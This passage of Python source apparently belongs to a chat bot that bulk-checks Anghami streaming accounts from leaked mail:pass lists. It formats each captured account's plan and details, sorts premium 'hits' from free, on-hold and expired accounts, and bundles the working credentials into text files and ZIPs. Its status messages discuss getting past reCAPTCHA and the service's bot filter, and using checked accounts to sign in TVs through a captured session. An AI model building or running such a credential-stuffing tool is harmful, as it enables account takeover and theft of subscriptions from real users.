    if isinstance(value, bool):
        return "Yes" if value else "No"
    return value


def plain_capture(cap, mailpass=None):
    """Full capture for bot result files/ZIP (full phone)."""
    cap = cap or {}
    lines = []
    if mailpass:
        lines.append("Mail:Pass: %s" % mailpass)
    for header, rows in CAPTURE_GROUPS:
        shown = [(label, key) for label, key in rows
                 if _row_value(cap, key) is not None]
        if not shown:
            continue
        lines.append("─" * 40)
        lines.append(header)
        lines.extend("%s: %s" % (label, _row_value(cap, key))
                     for label, key in shown)
    return "\n".join(lines)



def format_anghami_card(cap, footer=None):
    cap = cap or {}
    labels = dict(_CARD_LABELS)
    sections = []
    for header, slot, fallback, keys in _CARD_GROUPS:
        rows_out = [(labels[k], _row_value(cap, k))

                    for k in keys if k in labels

                    and _row_value(cap, k) is not None]

        if rows_out:

            sections.append({
            "header": header, "slot": slot,
            "fallback": fallback, "rows": rows_out})
    title = "Anghami capture"
    if cap.get("plan"):
        title += " — %s" % cap["plan"]
    return uiformat.capture_card(title, sections, footer=footer,
                                 title_slot="success",
                                 title_fallback="🎧")


def format_anghami_failure(verdict, detail):
    msgs = {
        "wrong_password": "Anghami rejected the identifier/password.",
        "captcha": "Anghami asked for a reCAPTCHA token — "
                   "requests login cannot pass it; the password "
                   "was NOT proven wrong.",
        "bot_blocked": "Anghami's bot filter blocked the login "
                       "— password NOT tested. Needs clean "
                       "egress, not a new password.",
        "rate_limited": "Anghami rate-limited the login — wait "
                        "and retry once.",
        "network_timeout": "Anghami gateway timed out — "
                           "password NOT tested. Retry once.",
        "network": "Network error reaching Anghami — password "
                   "NOT tested.",
        "gateway_rejected": "Anghami gateway rejected the "
                            "request shape (209) — password NOT "
                            "tested.",
        "login_rejected": "Anghami rejected the login — not "
                          "proven to be a wrong password.",
        "invalid_code": "Anghami did not recognise that TV "
                        "code (wrong or expired).",
        "session_expired": "Anghami session expired — "
                           "re-check the account with "
                           "/anghami, then immediately send "
                           "a fresh TV code to /anghamitv.",
        "session_incomplete": "Session file is incomplete "
                              "(missing reqKey/resKey) — "
                              "run the bookmarklet again "
                              "after login.",
        "no_accounts": "No Anghami account loaded — send "
                       "/anghami and check an account first.",
        "tv_not_proven": "Anghami TV code approval is not "
                         "live-proven from the bot yet — see "
                         "below.",
        "approval_sent_unconfirmed":
            "📺 Approval sent — check your TV screen now. "
            "Anghami replied 200 with no error; if the TV "
            "signed in, it worked.",
    }
    bullets = [msgs.get(verdict, "Anghami check failed.")]
    if detail and detail not in bullets[0]:
        bullets.append(detail)
    if verdict == "approval_sent_unconfirmed":
        return uiformat.capture_card(
            "Anghami TV — approval sent, check TV",
            [{"header": "What happened", "slot": "success",
              "fallback": "📺", "bullets": bullets}],
            title_slot="success", title_fallback="🎧")
    return uiformat.capture_card(
        "Anghami check failed",
        [{"header": "What happened", "slot": "error",
          "fallback": "❌", "bullets": bullets}],
        title_slot="error", title_fallback="🎧")


def plan_breakdown(results):
    from collections import Counter
    c = Counter()
    for r in results:
        if not r.get("alive"):
            continue
        cap = r.get("capture") or {}
        label = cap.get("plan_label") or cap.get("plan") or \
            ("Premium" if cap.get("is_premium") else "Free")
        c[str(label).replace("Anghami ", "")] += 1
    return dict(c.most_common())


def _breakdown_text(results):
    b = plan_breakdown(results)
    if not b:
        return "👑 Premium: 0  •  🆓 Free: 0"
    icons = {"Free": "🆓", "Unactivated": "⚪", "Gold": "🥇", "Plus Family": "👨‍👩‍👧",
             "Plus Student": "🎓"}
    return "  •  ".join("%s %s: %d" % (
        icons.get(k, "👑"), k, v) for k, v in b.items())


def _counts(results):
    alive = [r for r in results if r.get("alive")]
    premium = sum(1 for r in alive
                  if (r.get("capture") or {}).get("is_premium"))
    base = sc.counts(results)
    base.update({"alive": len(alive),
            "plans": plan_breakdown(results),
            "failed": len(results) - len(alive)})
    return base


def format_anghami_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, plans=None, results=None,
                            elapsed_s=None, last_hits=None,
                            bad=None, errors=None,
                                  on_hold=0, expired=0):
    if bad is None:
        bad = failed - (errors or 0)
    if errors is None:
        errors = max(0, failed - bad)
    return uiformat.progress_card(
        "Anghami", done, total, hits=premium, bad=bad, free=free,
        errors=errors, elapsed_s=elapsed_s, last_hits=last_hits,
        on_hold=on_hold, expired=expired)

def format_anghami_summary(results, total, meta=None,
                           stopped=None):
    meta = meta or {}
    c = _counts(results)
    bullets = [
        "Checked: %d/%d" % (len(results), total),
        "✅ Hits: %d  (%s)"
        % (c["hit"], _breakdown_text(results)),
        "🆓 Free: %d" % c["free"],
        "⏸ On-Hold: %d" % c["on_hold"],
        "⌛ Expired: %d" % c["expired"],
        "❌ Bad: %d" % c["bad"],
        "🔵 Retrying: %d" % c["retrying"],
    ]
    if meta.get("skipped"):
        bullets.append("Skipped lines: %d" % meta["skipped"])
    if meta.get("duplicates"):
        bullets.append("Duplicates removed: %d"
                       % meta["duplicates"])
    if meta.get("capped"):
        bullets.append("Over the %d cap, not checked: %d"
                       % (meta.get("cap") or BULK_CAP,
                          meta["capped"]))
    if stopped:
        bullets.append(
            "⏸ Stopped early (%s) — %d account(s) not checked. "
            "Partial results below; wait before retrying the "
            "rest." % (stopped, max(0, total - len(results))))
    if c["alive"]:
        bullets.append("Alive accounts saved for /anghamitv "
                       "(strongest first, 12h).")
    bullets.append("PREMIUM ONLY accepted: results/ZIP contain "
                   "premium accounts only (mail:pass premium "
                   "only); Free/On-Hold/Expired in separate "
                   "files, never mixed into hits.")
    return uiformat.capture_card(
        "Anghami bulk check done",
        [{"header": "Summary", "slot": "success",
          "fallback": "🎧", "bullets": bullets}],
        title_slot="success", title_fallback="🎧")


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    meta = meta or {}
    c = _counts(results)
    lines = ["Anghami check results",
             "Source: %s" % (source_name or "bot input"),
             "Checked: %d/%d  Alive: %d (%s)"
             "  Failed: %d" % (len(results),
                               total if total is not None
                               else len(results), c["alive"],
                               _breakdown_text(results),
                               c["failed"])]
    if meta.get("skipped") or meta.get("duplicates") \
            or meta.get("capped"):
        lines.append("Skipped lines: %d  Duplicates: %d  "
                     "Over cap: %d" % (meta.get("skipped", 0),
                                        meta.get("duplicates", 0),
                                        meta.get("capped", 0)))
    if stopped:
        lines.append("Stopped early: %s (partial results)"
                     % stopped)
    lines.append("PREMIUM ACTIVE hits below only; Free / "
                 "On-Hold / Expired in separate files.")
    lines.append("")
    premium_results = sc.premium_results(results)
    # Horizontal: ONE pipe line per premium account.
    for r in premium_results:
        lines.append(sc.pipe_line(
            r.get("capture") or {}, CAPTURE_ROWS,
            mailpass=r.get("mailpass")
            if r.get("alive") else None))
    return "\n".join(lines) + "\n"


def render_free_file(results, source_name=""):
    """FREE file: free/expired-alive only, pipe lines."""
    return sc.render_free_results(
        "Anghami", CAPTURE_ROWS, (), results, source_name)


def build_hits_zip(results, source_name=""):
    alive = sc.premium_results(results)
    if not alive and not (sc.free_results(results)
                          or sc.on_hold_results(results)
                          or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if alive:
            zf.writestr("hits.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(alive, 1):
            cap = r.get("capture") or {}
            kind = re.sub(r"[^a-z0-9]+","_",str(cap.get("plan_label") or cap.get("plan") or "premium").lower()).strip("_")
            zf.writestr("captures/%03d_%s.txt" % (i, kind),
                        sc.pipe_line(cap, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(zf, "Anghami", CAPTURE_ROWS, (),
                              results, source_name)
    return buf.getvalue()


def build_premium_zip(results, source_name=""):
    """Premium-only ZIP: premium.txt + captures (mail:pass)."""
    premium = sc.premium_results(results)
    if not premium and not (sc.free_results(results)
                            or sc.on_hold_results(results)
                            or sc.expired_results(results)
                            or sc.problem_results(results)):
        return None
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if premium:
            zf.writestr("premium.txt", render_results_file(
                results, source_name))
        for i, r in enumerate(premium, 1):
            zf.writestr("captures/%03d_premium.txt" % i,
                        sc.pipe_line(r.get("capture") or {}, CAPTURE_ROWS, mailpass=r.get("mailpass"))
                        + "\n")
        sc._write_all_category_folders(zf, "Anghami", CAPTURE_ROWS, (),
                              results, source_name)
    return buf.getvalue()
